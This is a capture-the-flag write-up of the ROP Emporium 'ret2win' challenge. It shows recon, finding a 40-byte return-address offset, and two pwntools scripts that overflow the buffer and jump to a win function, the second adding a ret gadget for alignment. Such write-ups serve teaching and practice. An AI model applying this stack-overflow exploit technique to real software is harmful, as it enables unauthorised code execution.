---
description: Basic Ret2Win Chall
---

# Ret2Win

{% embed url="https://ropemporium.com/challenge/ret2win.html" %}

## Reconnaisance

First, We will check the program security&#x20;

<figure><img src="../../../.gitbook/assets/image (26).png" alt=""><figcaption></figcaption></figure>

We can see that the only security flag that on is `NX` that means we overflow the stack without any problem.

Next, We will use gdb to check the function and scanning the vuln.

<figure><img src="../../../.gitbook/assets/image (27).png" alt=""><figcaption></figcaption></figure>

Given 3 function, `main` only calling `pwnme` and `ret2wi` only calling `system('/bin/cat flag.txt')` that means the vuln is located at `pwnme`.

<figure><img src="../../../.gitbook/assets/image (2).png" alt=""><figcaption></figcaption></figure>

As we can see here, Buffer overflow is possible since the input is bigger than the buffer.

## Exploit steps

{% stepper %}
{% step %}
### Find RIP offset

Using De Brujin Sequence

<figure><img src="../../../.gitbook/assets/image (1) (1).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2) (1).png" alt=""><figcaption></figcaption></figure>

Alright, we got the offset which is 40.
{% endstep %}

{% step %}
### Scripting

We need to send  a payload that filled the offset then overwrite the saved RIP means we need to send 40 random bytes then ret2win address.&#x20;

```python
#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF('ret2win', checksec=False)

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        host = args.HOST or 'localhost'
        port = int(args.PORT or 1337)
        return remote(host, port)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
b *pwnme+109
continue
'''.format(**locals())

io = start()

rop = ROP(exe)

payload = flat(b'A'*40, exe.sym['ret2win'])
io.sendline(payload)

io.interactive()
```
{% endstep %}

{% step %}
### Debug

After I run the script, The flag is appear but we succesfully enter the `ret2win`. I assume we need to align using `ret` gadget

```python
#!/usr/bin/env python3
from pwn import *

exe = context.binary = ELF('ret2win', checksec=False)

def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.REMOTE:
        host = args.HOST or 'localhost'
        port = int(args.PORT or 1337)
        return remote(host, port)
    elif args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

gdbscript = '''
b *pwnme+109
continue
'''.format(**locals())

io = start()

rop = ROP(exe)

payload = flat(b'A'*40, rop.find_gadget(["ret"])[0] ,exe.sym['ret2win'])
io.sendline(payload)

io.interactive()

```
{% endstep %}
{% endstepper %}

## Flag

<figure><img src="../../../.gitbook/assets/image (3).png" alt=""><figcaption></figcaption></figure>

{% hint style="info" %}
Solver : [@Kurond](https://github.com/Kurosue)
{% endhint %}
